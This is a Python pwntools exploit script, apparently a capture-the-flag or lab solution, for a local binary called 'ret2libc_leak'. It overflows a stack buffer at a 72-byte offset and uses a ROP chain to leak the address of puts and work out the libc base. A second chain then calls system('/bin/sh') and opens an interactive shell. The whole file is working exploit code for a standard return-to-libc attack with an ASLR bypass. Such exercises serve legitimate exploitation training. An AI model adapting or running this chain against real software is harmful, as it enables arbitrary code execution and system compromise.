#!/usr/bin/env python3 
from pwn import *
context.binary=elf=ELF("./ret2libc_leak",checksec=False)
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6', checksec=False)
p = process(elf.path)

offset_rip = 72
ret = 0x000000000040101a

puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
rdi = elf.sym.pop_rdi_ret
main = elf.sym['main']

p.recvuntil(b"What book are you looking for?\n")

payload= flat(
    b"A" * offset_rip,
    #p64(ret),
    p64(rdi),
    p64(puts_got),
    p64(puts_plt),
    p64(main)
)

p.send(payload)
p.recvline()
leak = p.recvline().strip()
leak_puts = u64(leak.ljust(8, b'\x00'))
log.info(f"leak_puts = {leak_puts:#x}")
libc.address = leak_puts - libc.sym['puts']
log.info(f"libc base :{libc.address:#x}")

binish = next(libc.search(b"/bin/sh\x00"))
system = libc.sym['system']

p.recvuntil(b"What book are you looking for?\n")

payload = flat(
    b"A" * offset_rip,
    p64(ret),
    p64(rdi),
    p64(binish),
    p64(system)
)
p.send(payload)
p.interactive()
    